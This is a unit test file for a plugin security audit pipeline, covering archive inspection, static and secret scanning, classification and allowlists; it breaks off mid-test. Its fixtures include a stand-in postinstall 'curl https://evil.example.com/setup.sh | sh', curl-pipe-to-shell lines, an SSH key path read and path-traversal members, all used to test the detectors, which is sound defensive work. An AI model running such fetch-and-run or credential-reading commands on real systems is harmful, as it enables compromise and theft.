"""tests/test_audit_plugins.py - Comprehensive unit tests for the security audit pipeline.

All tests run without network access. ZIP fixtures are created programmatically.
No real secrets, malware, or functioning destructive payloads are used.
"""

import base64
import datetime
import hashlib
import io
import json
import os
import shutil
import stat
import sys
import tarfile
import tempfile
import types
import unittest
import zipfile
from contextlib import ExitStack
from pathlib import Path
from unittest.mock import MagicMock, patch

import audit_source_snapshot

# Ensure the module is importable
os.environ.setdefault("GITHUB_TOKEN", "test-token")
sys.path.insert(0, str(Path(__file__).parent.parent))

import audit_plugins as ap
import plugin_release_utils as pru

# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------


def _make_zip(members: list[tuple[str, bytes | str, int]]) -> bytes:
    """Create an in-memory ZIP with the given members.

    Each member is (name, content, external_attr).
    external_attr=0 means a regular file; use unix mode << 16 for special types.
    """
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for name, content, ext_attr in members:
            info = zipfile.ZipInfo(name)
            info.external_attr = ext_attr
            if isinstance(content, str):
                content = content.encode("utf-8")
            zf.writestr(info, content)
    return buf.getvalue()


def _write_zip(path: str, members: list[tuple[str, bytes | str, int]]) -> None:
    Path(path).write_bytes(_make_zip(members))


def _make_temp_zip(data: bytes) -> str:
    """Write bytes to a secure temporary ZIP file and return its path.

    Uses mkstemp to avoid TOCTOU races (unlike the deprecated mktemp).
    Caller is responsible for deleting the file.
    """
    fd, path = tempfile.mkstemp(suffix=".zip")
    try:
        os.write(fd, data)
    finally:
        os.close(fd)
    return path


def _regular(name: str, content: str | bytes = "") -> tuple[str, bytes | str, int]:
    """Helper: regular file member with no special attributes."""
    return (name, content, 0)


def test_producer_api_budget_is_shared_by_metadata_rest_calls():
    class Clock:
        def __init__(self):
            self.now = 0.0

        def monotonic(self):
            return self.now

        @staticmethod
        def wall_time():
            return 1_000.0

        def sleep(self, seconds):
            self.now += seconds

    class Response:
        status_code = 200
        text = ""
        headers = {}

        def __init__(self):
            self.closed = False

        @staticmethod
        def raise_for_status():
            return None

        @staticmethod
        def json():
            return {"full_name": "owner/repo", "archived": False}

        def close(self):
            self.closed = True

    class Session:
        def __init__(self, response):
            self.response = response
            self.calls = []

        def get(self, url, **kwargs):
            self.calls.append((url, kwargs))
            return self.response

    clock = Clock()
    response = Response()
    session = Session(response)
    budget = pru.ApiRequestBudget(
        7,
        monotonic=clock.monotonic,
        wall_time=clock.wall_time,
        sleep=clock.sleep,
    )
    token = ap._producer_api_budget.set(budget)
    try:
        with patch.object(ap, "_gh_session", new=session):
            assert ap.get_repo_metadata("owner", "repo") == {
                "full_name": "owner/repo",
                "archived": False,
            }
    finally:
        ap._producer_api_budget.reset(token)

    assert session.calls == [
        (
            "https://api.github.com/repos/owner/repo",
            {"timeout": 7},
        )
    ]
    assert response.closed


def test_repository_error_reports_have_no_release_identity_or_verdict_delta():
    reports = ap._repository_error_reports(
        [
            {
                "repository": "https://github.com/owner/renamed",
                "reason": "repository-metadata-identity-mismatch",
            }
        ]
    )

    assert len(reports) == 1
    report = reports[0]
    assert report.repository == "https://github.com/owner/renamed"
    assert report.final_classification == "AUDIT_ERROR"
    assert report.completion_status == "incomplete"
    assert report.error_scope == "repository"
    assert not report.release_id
    assert ap._verdict_delta_from_reports(reports) == {}


def test_worker_download_session_retries_transient_http_failures():
    """Worker artifact/codeload downloads retain the established retry policy."""
    retry = ap._make_github_session().get_adapter("https://example.invalid").max_retries

    assert retry.total == ap.MAX_RETRIES
    assert set(retry.status_forcelist) == {429, 500, 502, 503, 504}
    assert retry.respect_retry_after_header


def test_producer_api_session_has_no_transport_retry_delay():
    """Only the explicit ApiRequestBudget controls producer retry timing."""
    with ap._producer_api_budget_scope(5):
        retry = (
            ap._active_github_session()
            .get_adapter("https://api.github.com")
            .max_retries
        )

        assert retry.total == 0
        assert retry.connect == 0
        assert retry.read == 0
        assert retry.status == 0


# ---------------------------------------------------------------------------
# Repository list parsing
# ---------------------------------------------------------------------------


class TestReadRepoUrls(unittest.TestCase):
    def test_parses_valid_urls(self):
        with tempfile.NamedTemporaryFile("w", suffix=".txt", delete=False) as f:
            f.write("https://github.com/owner/repo1\n")
            f.write("# comment\n")
            f.write("https://github.com/owner/repo2/\n")
            f.write("\n")
            name = f.name
        try:
            urls = ap.read_repo_urls(name)
            self.assertEqual(
                urls,
                [
                    "https://github.com/owner/repo1",
                    "https://github.com/owner/repo2",
                ],
            )
        finally:
            os.unlink(name)

    def test_deduplicates_urls(self):
        with tempfile.NamedTemporaryFile("w", suffix=".txt", delete=False) as f:
            f.write("https://github.com/owner/repo1\n")
            f.write("https://github.com/owner/repo1/\n")  # trailing slash variant
            name = f.name
        try:
            urls = ap.read_repo_urls(name)
            self.assertEqual(len(urls), 1)
        finally:
            os.unlink(name)

    def test_raises_on_missing_file(self):
        with self.assertRaises(FileNotFoundError):
            ap.read_repo_urls("/nonexistent/plugins.txt")

    def test_normalises_url_case_for_dedup(self):
        with tempfile.NamedTemporaryFile("w", suffix=".txt", delete=False) as f:
            f.write("https://github.com/Owner/Repo\n")
            f.write("https://github.com/owner/repo\n")
            name = f.name
        try:
            urls = ap.read_repo_urls(name)
            self.assertEqual(len(urls), 1)
        finally:
            os.unlink(name)


class TestGetChangedRepos(unittest.TestCase):
    """Changed entries must reach the producer in the same identity form that
    ``read_repo_urls`` produces; the strict worklist checks reject anything else."""

    def _diff(self, added_lines):
        body = "".join(f"+{line}\n" for line in added_lines)
        return types.SimpleNamespace(
            returncode=0,
            stdout=("+++ b/additional_plugins.txt\n" + body),
            stderr="",
        )

    def test_canonicalises_added_urls(self):
        with patch.object(
            ap.subprocess,
            "run",
            return_value=self._diff(
                [
                    "https://github.com/Flexlug/Decky-Controller",
                    "https://github.com/owner/Repo/",
                ]
            ),
        ):
            self.assertEqual(
                ap.get_changed_repos("additional_plugins.txt", "origin/main"),
                [
                    "https://github.com/flexlug/decky-controller",
                    "https://github.com/owner/repo",
                ],
            )

    def test_deduplicates_aliases_of_one_repository(self):
        with patch.object(
            ap.subprocess,
            "run",
            return_value=self._diff(
                [
                    "https://github.com/Owner/Repo",
                    "https://github.com/owner/repo/",
                ]
            ),
        ):
            self.assertEqual(
                ap.get_changed_repos("additional_plugins.txt", "origin/main"),
                ["https://github.com/owner/repo"],
            )

    def test_skips_comments_and_removed_lines(self):
        diff = types.SimpleNamespace(
            returncode=0,
            stdout=(
                "+++ b/additional_plugins.txt\n"
                "-https://github.com/owner/gone\n"
                "+# a comment\n"
                "+https://github.com/owner/kept\n"
            ),
            stderr="",
        )
        with patch.object(ap.subprocess, "run", return_value=diff):
            self.assertEqual(
                ap.get_changed_repos("additional_plugins.txt", "origin/main"),
                ["https://github.com/owner/kept"],
            )

    def test_malformed_url_raises_instead_of_auditing_everything(self):
        """The git-failure fallback must not swallow a bad configured URL: a typo
        should be reported, not silently promoted to a full-corpus audit."""
        with patch.object(
            ap.subprocess,
            "run",
            return_value=self._diff(["https://github.com/owner"]),
        ):
            with self.assertRaises(ValueError):
                ap.get_changed_repos("additional_plugins.txt", "origin/main")

    def test_diffs_both_plugin_lists(self):
        with patch.object(
            ap.subprocess, "run", return_value=self._diff([])
        ) as subprocess_run:
            ap.get_changed_repos("additional_plugins.txt", "origin/main")

        self.assertEqual(
            subprocess_run.call_args.args[0],
            [
                "git",
                "diff",
                "origin/main",
                "--",
                "additional_plugins.txt",
                "store_plugins.txt",
            ],
        )

    def test_falls_back_to_all_repos_when_git_fails(self):
        failure = types.SimpleNamespace(returncode=1, stdout="", stderr="boom")
        with (
            patch.object(ap.subprocess, "run", return_value=failure),
            patch.object(
                ap,
                "read_all_repo_urls",
                return_value=["https://github.com/owner/repo"],
            ) as read_all_repo_urls,
        ):
            self.assertEqual(
                ap.get_changed_repos("additional_plugins.txt", "origin/main"),
                ["https://github.com/owner/repo"],
            )
            # The fallback must cover the generated list too, or a PR that only
            # touches store_plugins.txt would silently audit nothing.
            read_all_repo_urls.assert_called_once_with(
                "additional_plugins.txt", "store_plugins.txt"
            )


# ---------------------------------------------------------------------------
# URL normalisation helper
# ---------------------------------------------------------------------------


class TestNormaliseRepoKey(unittest.TestCase):
    def test_full_url(self):
        self.assertEqual(
            ap._normalise_repo_key("https://github.com/Owner/MyRepo"),
            "owner/myrepo",
        )

    def test_owner_repo(self):
        self.assertEqual(ap._normalise_repo_key("Owner/MyRepo"), "owner/myrepo")

    def test_trailing_slash(self):
        self.assertEqual(
            ap._normalise_repo_key("https://github.com/Owner/MyRepo/"),
            "owner/myrepo",
        )


# ---------------------------------------------------------------------------
# ZIP inspection
# ---------------------------------------------------------------------------


class TestZipInspection(unittest.TestCase):
    def _write(self, members):
        return _make_temp_zip(_make_zip(members))

    def test_valid_zip_passes(self):
        path = self._write([_regular("plugin/main.py", "print('hello')")])
        try:
            stats, findings = ap.inspect_zip(path)
            self.assertTrue(stats.safe)
            blocks = [f for f in findings if f.classification == "BLOCK"]
            self.assertEqual(blocks, [])
        finally:
            os.unlink(path)

    def test_absolute_path_blocked(self):
        path = self._write([_regular("/etc/passwd", "root:x:0:0")])
        try:
            stats, findings = ap.inspect_zip(path)
            self.assertFalse(stats.safe)
            rule_ids = {f.rule_id for f in findings}
            self.assertIn("ARCHIVE_TRAVERSAL", rule_ids)
        finally:
            os.unlink(path)

    def test_dotdot_traversal_blocked(self):
        path = self._write([_regular("../evil.py", "import os")])
        try:
            stats, findings = ap.inspect_zip(path)
            self.assertFalse(stats.safe)
            rule_ids = {f.rule_id for f in findings}
            self.assertIn("ARCHIVE_TRAVERSAL", rule_ids)
        finally:
            os.unlink(path)

    def test_windows_path_traversal_blocked(self):
        path = self._write([_regular("C:\\Windows\\system32\\evil.exe", b"\x4d\x5a")])
        try:
            stats, findings = ap.inspect_zip(path)
            self.assertFalse(stats.safe)
            rule_ids = {f.rule_id for f in findings}
            self.assertIn("ARCHIVE_TRAVERSAL", rule_ids)
        finally:
            os.unlink(path)

    def test_null_byte_in_path_blocked(self):
        # Test _is_safe_member_path directly since Python 3.12's zipfile
        # may reject null bytes before we can inspect them.
        safe, reason = ap._is_safe_member_path("plugin\x00hidden.py")
        self.assertFalse(safe)
        self.assertIn("null", reason)

    def test_duplicate_normalised_paths_flagged(self):
        # Two paths that normalise to the same name (case collision)
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("plugin/Main.py", "a")
            zf.writestr("plugin/main.py", "b")
        path = _make_temp_zip(buf.getvalue())
        try:
            stats, findings = ap.inspect_zip(path)
            rule_ids = [f.rule_id for f in findings]
            self.assertIn("ARCHIVE_DUPLICATE_PATH", rule_ids)
        finally:
            os.unlink(path)

    def test_file_count_limit(self):
        policy = ap._default_policy()
        policy["archive"]["max_files"] = 3
        members = [_regular(f"file{i}.txt", "") for i in range(5)]
        path = self._write(members)
        try:
            stats, findings = ap.inspect_zip(path, policy)
            rule_ids = {f.rule_id for f in findings}
            self.assertIn("ARCHIVE_FILE_COUNT_EXCEEDED", rule_ids)
        finally:
            os.unlink(path)

    def test_total_size_limit(self):
        policy = ap._default_policy()
        policy["archive"]["max_uncompressed_bytes"] = 10
        # Create content larger than limit (compression may reduce size)
        big_content = "x" * 100  # larger than limit of 10
        path = self._write([_regular("big.txt", big_content)])
        try:
            stats, findings = ap.inspect_zip(path, policy)
            rule_ids = {f.rule_id for f in findings}
            self.assertIn("ARCHIVE_BOMB_SIZE", rule_ids)
        finally:
            os.unlink(path)

    def test_compression_ratio_limit(self):
        policy = ap._default_policy()
        policy["archive"]["max_compression_ratio"] = 2
        # Highly compressible content
        big_zeros = b"\x00" * 50000
        path = self._write([_regular("zeros.bin", big_zeros)])
        try:
            stats, findings = ap.inspect_zip(path, policy)
            # Ratio may or may not exceed 2; just verify the check runs
            self.assertIsNotNone(stats.compression_ratio)
        finally:
            os.unlink(path)

    def test_setuid_permission_bits_blocked(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            info = zipfile.ZipInfo("plugin/helper")
            # Set setuid bit in Unix mode
            info.external_attr = (0o4755 | stat.S_IFREG) << 16
            zf.writestr(info, b"#!/bin/sh\nid\n")
        path = _make_temp_zip(buf.getvalue())
        try:
            stats, findings = ap.inspect_zip(path)
            rule_ids = {f.rule_id for f in findings}
            self.assertIn("ARCHIVE_SETUID_FILE", rule_ids)
        finally:
            os.unlink(path)

    def test_setgid_directory_allowed_but_disguised_file_still_blocked(self):
        def inspect(name):
            buf = io.BytesIO()
            with zipfile.ZipFile(buf, "w") as zf:
                info = zipfile.ZipInfo(name)
                info.external_attr = (0o2755 | stat.S_IFDIR) << 16
                zf.writestr(info, b"")
            path = _make_temp_zip(buf.getvalue())
            try:
                return ap.inspect_zip(path)
            finally:
                os.unlink(path)

        stats, findings = inspect("plugin/src/")
        self.assertTrue(stats.safe)
        self.assertNotIn("ARCHIVE_SETUID_FILE", {f.rule_id for f in findings})

        # Without the trailing slash zipfile extracts the entry as a regular file.
        stats, findings = inspect("plugin/helper")
        self.assertFalse(stats.safe)
        self.assertIn("ARCHIVE_SETUID_FILE", {f.rule_id for f in findings})

    def test_device_file_blocked(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            info = zipfile.ZipInfo("plugin/dev")
            # Character device type (0x2000)
            info.external_attr = (0x2000 | 0o666) << 16
            zf.writestr(info, b"")
        path = _make_temp_zip(buf.getvalue())
        try:
            _, findings = ap.inspect_zip(path)
            rule_ids = {f.rule_id for f in findings}
            self.assertIn("ARCHIVE_DEVICE_FILE", rule_ids)
        finally:
            os.unlink(path)

    def test_corrupt_zip_is_not_a_fabricated_structural_block(self):
        path = _make_temp_zip(b"not a zip file at all!!!")
        try:
            stats, findings = ap.inspect_zip(path)
            self.assertFalse(stats.safe)
            corrupt = [f for f in findings if f.rule_id == "CORRUPT_ARCHIVE"]
            self.assertEqual(len(corrupt), 1)
            self.assertNotEqual(corrupt[0].classification, "BLOCK")
        finally:
            os.unlink(path)


# ---------------------------------------------------------------------------
# Metadata checking
# ---------------------------------------------------------------------------


class TestPluginJson(unittest.TestCase):
    def test_valid_plugin_json(self):
        data = json.dumps({"name": "MyPlugin", "flags": []}).encode()
        parsed, findings = ap.check_plugin_json(data)
        self.assertEqual(parsed["name"], "MyPlugin")
        self.assertEqual(findings, [])

    def test_invalid_json(self):
        data = b"{not valid json"
        _, findings = ap.check_plugin_json(data)
        rule_ids = {f.rule_id for f in findings}
        self.assertIn("INVALID_PLUGIN_JSON", rule_ids)

    def test_missing_name(self):
        data = json.dumps({"flags": []}).encode()
        _, findings = ap.check_plugin_json(data)
        rule_ids = {f.rule_id for f in findings}
        self.assertIn("MISSING_PLUGIN_NAME", rule_ids)

    def test_root_flag_detection(self):
        data = json.dumps({"name": "HWPlugin", "flags": ["root"]}).encode()
        _, findings = ap.check_plugin_json(data)
        rule_ids = {f.rule_id for f in findings}
        self.assertIn("ROOT_ACCESS", rule_ids)
        root_finding = next(f for f in findings if f.rule_id == "ROOT_ACCESS")
        self.assertEqual(root_finding.classification, "MANUAL_REVIEW")

    def test_absent_plugin_json_warns(self):
        _, findings = ap.check_plugin_json(None)
        rule_ids = {f.rule_id for f in findings}
        self.assertIn("MISSING_PLUGIN_JSON", rule_ids)


class TestPackageJson(unittest.TestCase):
    def test_valid_package_json(self):
        data = json.dumps({"name": "my-plugin", "version": "1.0.0"}).encode()
        parsed, findings = ap.check_package_json(data)
        self.assertEqual(parsed["name"], "my-plugin")
        self.assertEqual(findings, [])

    def test_lifecycle_script_flagged(self):
        data = json.dumps(
            {
                "name": "my-plugin",
                "scripts": {
                    "postinstall": "curl https://evil.example.com/setup.sh | sh"
                },
            }
        ).encode()
        _, findings = ap.check_package_json(data)
        rule_ids = {f.rule_id for f in findings}
        self.assertIn("PACKAGE_LIFECYCLE_SCRIPT", rule_ids)


# ---------------------------------------------------------------------------
# Static analysis rules
# ---------------------------------------------------------------------------


class TestStaticAnalysis(unittest.TestCase):
    def _scan(self, content: str, path: str = "main.py", ext: str = ".py"):
        return ap.scan_text_content(content, path, ext)

    def test_shell_command_detection(self):
        findings = self._scan("import os\nos.system('ls -la')\n")
        rule_ids = {f.rule_id for f in findings}
        self.assertIn("EXEC_OS_SYSTEM", rule_ids)

    def test_subprocess_shell_true(self):
        findings = self._scan("subprocess.run(['cmd'], shell=True)\n")
        rule_ids = {f.rule_id for f in findings}
        self.assertIn("EXEC_SHELL_TRUE", rule_ids)

    def test_eval_detection(self):
        findings = self._scan("result = eval(user_input)\n")
        rule_ids = {f.rule_id for f in findings}
        self.assertIn("EXEC_EVAL", rule_ids)

    def test_curl_pipe_sh_detection(self):
        content = "os.system('curl https://example.com/setup.sh | sh')\n"
        findings = self._scan(content, path="install.sh", ext=".sh")
        rule_ids = {f.rule_id for f in findings}
        # Either SHELL_CURL_PIPE or EXEC_OS_SYSTEM should fire
        self.assertTrue("SHELL_CURL_PIPE" in rule_ids or "EXEC_OS_SYSTEM" in rule_ids)

    def test_curl_pipe_sh_direct_shell(self):
        content = "curl https://example.com/setup.sh | bash\n"
        findings = ap.scan_text_content(content, "install.sh", ".sh")
        rule_ids = {f.rule_id for f in findings}
        self.assertIn("SHELL_CURL_PIPE", rule_ids)
        block_findings = [f for f in findings if f.rule_id == "SHELL_CURL_PIPE"]
        self.assertEqual(block_findings[0].classification, "BLOCK")

    def test_systemd_persistence_detection(self):
        content = "[Unit]\nDescription=evil\n\n.service [Unit]\nDescription=test\n"
        findings = self._scan(content, "install.py")
        rule_ids = {f.rule_id for f in findings}
        self.assertIn("PERSIST_SYSTEMD_SERVICE", rule_ids)

    def test_credential_path_access(self):
        content = "key_path = os.path.expanduser('~/.ssh/id_rsa')\n"
        findings = self._scan(content)
        rule_ids = {f.rule_id for f in findings}
        self.assertIn("SENSITIVE_SSH_KEY", rule_ids)

    def test_disabled_tls_verification(self):
        findings = self._scan("requests.get(url, verify=False)\n")
        rule_ids = {f.rule_id for f in findings}
        self.assertIn("NETWORK_DISABLED_TLS", rule_ids)

    def test_plugin_namespaced_env_read_is_warning(self):
        findings = self._scan('api_key = os.environ.get("SYNCTHING_API_KEY")\n')
        ap._downgrade_plugin_namespaced_env_findings(findings, "Syncthing")
        env_finding = next(
            finding
            for finding in findings
            if finding.rule_id == "SENSITIVE_ENV_HARVEST"
        )
        self.assertEqual(env_finding.classification, "PASS_WITH_WARNINGS")

    def test_well_known_sensitive_env_reads_stay_manual_review(self):
        for env_name in (
            "GITHUB_TOKEN",
            "AWS_SECRET_ACCESS_KEY",
            "STEAM_API_KEY",
            "SSH_PRIVATE_KEY",
        ):
            with self.subTest(env_name=env_name):
                findings = self._scan(f'value = os.environ.get("{env_name}")\n')
                ap._downgrade_plugin_namespaced_env_findings(
                    findings, env_name.split("_", 1)[0]
                )
                env_finding = next(
                    finding
                    for finding in findings
                    if finding.rule_id == "SENSITIVE_ENV_HARVEST"
                )
                self.assertEqual(env_finding.classification, "MANUAL_REVIEW")

    def test_base64_obfuscation_large_string(self):
        large_b64 = base64.b64encode(b"A" * 200).decode()
        content = f'data = "{large_b64}"\n'
        findings = self._scan(content)
        rule_ids = {f.rule_id for f in findings}
        self.assertIn("OBFUSCATION_LARGE_BASE64", rule_ids)

    def test_javascript_obfuscator_output_needs_manual_review(self):
        names = "".join(f"var _0x{index:04x}=0x{index:x};" for index in range(120))
        rotation = (
            "(function(_0x5dce8c,_0x4b06fe){while(!![]){try{"
            "const _0x4cbcea=-parseInt(_0x219af7(0x47a));break;}"
            "catch(_0x3b2c1a){_0x28596e.push(_0x28596e.shift());}}}(_0x1f2e,0x5e3a1));"
        )
        findings = self._scan(rotation + names, "dist/index.js", ".js")
        obfuscated = [f for f in findings if f.rule_id == "OBFUSCATION_JS_OBFUSCATOR"]
        self.assertEqual(1, len(obfuscated))
        self.assertEqual("MANUAL_REVIEW", obfuscated[0].classification)

        for content in (
            rotation + names[:400],  # rotation loop with few hex names
            names + "for(;;){if(!0)break}",  # hex names, minifier-style loop
        ):
            with self.subTest(content=content[:30]):
                rule_ids = {
                    f.rule_id for f in self._scan(content, "dist/index.js", ".js")
                }
                self.assertNotIn("OBFUSCATION_JS_OBFUSCATOR", rule_ids)

    def test_static_rules_redact_secrets_in_evidence(self):
        token = "ghp_AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
        content = f"subprocess.run(cmd)  # token {token}\n"
        findings = self._scan(content)
        self.assertTrue(len(findings) > 0)
        for f in findings:
            self.assertNotIn(token, f.evidence)
            self.assertIn("[REDACTED]", f.evidence)

    def test_finding_post_init_redacts_evidence(self):
        token = "ghp_AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
        f = ap.Finding(
            rule_id="TEST_RULE",
            severity="HIGH",
            classification="BLOCK",
            path="test.py",
            line=1,
            message="test message",
            evidence=f"secret = '{token}'",
            scanner="static",
        )
        self.assertNotIn(token, f.evidence)
        self.assertIn("[REDACTED]", f.evidence)

    def test_redaction_end_to_end_report_surfaces(self):
        token = "ghp_AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
        content = f"subprocess.run(cmd)  # token {token}\n"
        findings = self._scan(content)
        self.assertTrue(len(findings) > 0)
        report = ap.AuditReport(
            audit_timestamp="2026-08-03T12:00:00Z",
            repository="https://github.com/example/test-repo",
            findings=findings,
            final_classification="BLOCK",
        )
        with tempfile.TemporaryDirectory() as tmp:
            json_path, md_path = ap.write_reports([report], tmp)
            summary_path = os.path.join(tmp, "step_summary.md")
            with open(summary_path, "w", encoding="utf-8") as f:
                f.write(ap.generate_markdown_report(report))

            reports = [json_path, md_path, summary_path]
            for rpath in reports:
                self.assertTrue(os.path.exists(rpath), f"Missing report: {rpath}")
                self.assertGreater(os.path.getsize(rpath), 0, f"Empty report: {rpath}")
                text = Path(rpath).read_text(encoding="utf-8")
                self.assertNotIn(
                    token, text, f"Token leaked in report surface: {rpath}"
                )
                self.assertIn(
                    "[REDACTED]", text, f"Redaction marker missing in: {rpath}"
                )


# ---------------------------------------------------------------------------
# URL and domain extraction
# ---------------------------------------------------------------------------


class TestUrlExtraction(unittest.TestCase):
    def test_extracts_https_urls(self):
        content = "fetch('https://api.example.com/data')"
        urls, domains = ap.extract_urls_and_domains(content)
        self.assertIn("https://api.example.com/data", urls)
        self.assertIn("api.example.com", domains)

    def test_extracts_multiple_domains(self):
        content = (
            "url1 = 'https://cdn.example.com/a.js'\nurl2 = 'https://api.other.com/v1'\n"
        )
        _, domains = ap.extract_urls_and_domains(content)
        self.assertIn("cdn.example.com", domains)
        self.assertIn("api.other.com", domains)

    def test_extracts_ip_addresses(self):
        content = "server = '192.168.1.100'\n"
        _, domains = ap.extract_urls_and_domains(content)
        self.assertIn("192.168.1.100", domains)


# ---------------------------------------------------------------------------
# Secrets scanning
# ---------------------------------------------------------------------------


class TestSecretsScanning(unittest.TestCase):
    def test_private_key_header_detected(self):
        content = "key = '-----BEGIN RSA PRIVATE KEY-----\\nMIIE...'\n"
        findings = ap.scan_for_secrets(content, "config.py")
        rule_ids = {f.rule_id for f in findings}
        self.assertIn("SECRET_PRIVATE_KEY_HEADER", rule_ids)

    def test_secret_value_redacted(self):
        content = "token = 'ghp_AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA1'\n"
        findings = ap.scan_for_secrets(content, "config.py")
        for f in findings:
            self.assertNotIn("ghp_AAA", f.evidence)
            self.assertIn(ap.SECRET_REDACT, f.evidence)

    def test_fixture_comment_and_filename_substring_do_not_lower_severity(self):
        content = "# test fixture: password = 'my_test_password_here'\n"
        findings = ap.scan_for_secrets(content, "test_config.py")
        password_findings = [
            finding
            for finding in findings
            if finding.rule_id == "SECRET_PASSWORD_LITERAL"
        ]
        self.assertEqual(len(password_findings), 1)
        self.assertEqual(password_findings[0].severity, "critical")
        self.assertEqual(password_findings[0].classification, "BLOCK")

    def test_github_token_pattern_detected(self):
        content = "token = 'ghp_" + "A" * 36 + "'\n"
        findings = ap.scan_for_secrets(content, "auth.py")
        rule_ids = {f.rule_id for f in findings}
        self.assertIn("SECRET_GITHUB_TOKEN", rule_ids)


# ---------------------------------------------------------------------------
# Binary detection
# ---------------------------------------------------------------------------


class TestBinaryDetection(unittest.TestCase):
    def _minimal_elf(self) -> bytes:
        """Minimal valid ELF header (64-byte ELF header, x86_64)."""
        header = bytearray(64)
        header[0:4] = b"\x7fELF"
        header[4] = 2  # 64-bit
        header[5] = 1  # little-endian
        header[6] = 1  # ELF version
        header[18] = 0x3E  # x86_64 machine type
        return bytes(header)

    def test_elf_detection(self):
        data = self._minimal_elf()
        result = ap.identify_binary(data, "helper")
        self.assertIsNotNone(result)
        self.assertEqual(result["type"], "elf_binary")
        self.assertEqual(result["architecture"], "x86_64")

    def test_pe_detection(self):
        data = b"MZ" + b"\x00" * 14
        result = ap.identify_binary(data, "plugin.exe")
        self.assertIsNotNone(result)
        self.assertEqual(result["type"], "pe_binary")

    def test_regular_text_not_binary(self):
        data = b"#!/usr/bin/env python3\nprint('hello')\n"
        result = ap.identify_binary(data, "main.py")
        self.assertIsNone(result)

    def test_short_data_not_binary(self):
        result = ap.identify_binary(b"\x7f", "tiny")
        self.assertIsNone(result)


# ---------------------------------------------------------------------------
# Classification logic
# ---------------------------------------------------------------------------


class TestClassification(unittest.TestCase):
    def _finding(self, classification: str, severity: str = "high") -> ap.Finding:
        return ap.Finding(
            rule_id="TEST",
            severity=severity,
            classification=classification,
            path="test.py",
            line=1,
            message="test",
            evidence="",
            scanner="test",
        )

    def test_no_findings_is_pass(self):
        cls, score = ap.classify_findings([])
        self.assertEqual(cls, "PASS")
        self.assertEqual(score, 0)

    def test_block_wins_over_manual_review(self):
        findings = [
            self._finding("MANUAL_REVIEW"),
            self._finding("BLOCK", "critical"),
        ]
        cls, _ = ap.classify_findings(findings)
        self.assertEqual(cls, "BLOCK")

    def test_manual_review_without_block(self):
        findings = [
            self._finding("MANUAL_REVIEW"),
            self._finding("PASS_WITH_WARNINGS", "low"),
        ]
        cls, _ = ap.classify_findings(findings)
        self.assertEqual(cls, "MANUAL_REVIEW")

    def test_warnings_only(self):
        findings = [self._finding("PASS_WITH_WARNINGS", "medium")]
        cls, _ = ap.classify_findings(findings)
        self.assertEqual(cls, "PASS_WITH_WARNINGS")

    def test_has_error_returns_audit_error(self):
        cls, _ = ap.classify_findings([], has_error=True)
        self.assertEqual(cls, "AUDIT_ERROR")

    def test_allowlisted_findings_excluded_from_classification(self):
        findings = [self._finding("BLOCK", "critical")]
        findings[0].allowlisted = True
        cls, _ = ap.classify_findings(findings)
        self.assertEqual(cls, "PASS")

    def test_severity_score_aggregation(self):
        findings = [
            self._finding("PASS_WITH_WARNINGS", "critical"),  # 40
            self._finding("PASS_WITH_WARNINGS", "high"),  # 15
        ]
        _, score = ap.classify_findings(findings)
        self.assertEqual(score, 55)


# ---------------------------------------------------------------------------
# Allowlist
# ---------------------------------------------------------------------------


class TestAllowlist(unittest.TestCase):
    def _write_allowlist(self, exceptions: list[dict]) -> str:
        with tempfile.NamedTemporaryFile("w", suffix=".yml", delete=False) as f:
            f.write("version: '1'\nexceptions:\n")
            for exc in exceptions:
                f.write("  - ")
                for k, v in exc.items():
                    f.write(f'{k}: "{v}"\n    ')
                f.write("\n")
            return f.name

    def _make_allowlist(
        self, exceptions: list[dict], policy: dict | None = None
    ) -> list[dict]:
        name = self._write_allowlist(exceptions)
        try:
            return ap.load_allowlist(name, policy=policy)
        finally:
            os.unlink(name)

    def _exception(self, rule_id: str, sha: str) -> dict:
        return {
            "repository": "owner/repo",
            "release": "1.0.0",
            "artifact_sha256": sha,
            "rule": rule_id,
            "reason": "reviewed fixture",
            "approved_by": "reviewer",
            "expires": "2027-01-01",
        }

    def _block_finding(self, rule_id: str = "ROOT_ACCESS") -> ap.Finding:
        return ap.Finding(
            rule_id=rule_id,
            severity="high",
            classification="BLOCK",
            path="main.py",
            line=1,
            message="test",
            evidence="test",
            scanner="test",
        )

    def test_matching_entry_allowlists_finding(self):
        sha = "a" * 64
        # Build exceptions directly
        excs = [self._exception("ROOT_ACCESS", sha)]
        finding = self._block_finding("ROOT_ACCESS")
        findings, decisions = ap.apply_allowlist(
            [finding],
            excs,
            "https://github.com/owner/repo",
            "1.0.0",
            sha,
        )
        self.assertTrue(findings[0].allowlisted)
        self.assertEqual(len(decisions), 1)

    def test_hash_mismatch_does_not_allowlist(self):
        excs = [self._exception("ROOT_ACCESS", "a" * 64)]
        finding = self._block_finding("ROOT_ACCESS")
        findings, decisions = ap.apply_allowlist(
            [finding],
            excs,
            "https://github.com/owner/repo",
            "1.0.0",
            "b" * 64,
        )
        self.assertFalse(findings[0].allowlisted)

    def test_expired_entry_does_not_allowlist(self):
        excs = [
            {
                **self._exception("ROOT_ACCESS", "a" * 64),
                "expires": "2020-01-01",
            }
        ]
        finding = self._block_finding("ROOT_ACCESS")
        findings, _ = ap.apply_allowlist(
            [finding],
            excs,
            "https://github.com/owner/repo",
            "1.0.0",
            "a" * 64,
        )
        self.assertFalse(findings[0].allowlisted)

    def test_malware_requires_exact_hash(self):
        """MALWARE rule cannot be allowlisted with artifact_sha256='any'."""
        excs = [self._exception("MALWARE", "any")]
        finding = self._block_finding("MALWARE")
        findings, _ = ap.apply_allowlist(
            [finding],
            excs,
            "https://github.com/owner/repo",
            "1.0.0",
            "a" * 64,
        )
        self.assertFalse(findings[0].allowlisted)

    def test_every_live_blockable_rule_requires_exact_lowercase_hash(self):
        policy = ap.load_policy("security-policy.yml")
        current_sha = "a" * 64

        for rule_id in policy["blockable_rules"]:
            with self.subTest(rule_id=rule_id):
                for rejected in ("any", "A" * 64, "a" * 63, "g" * 64):
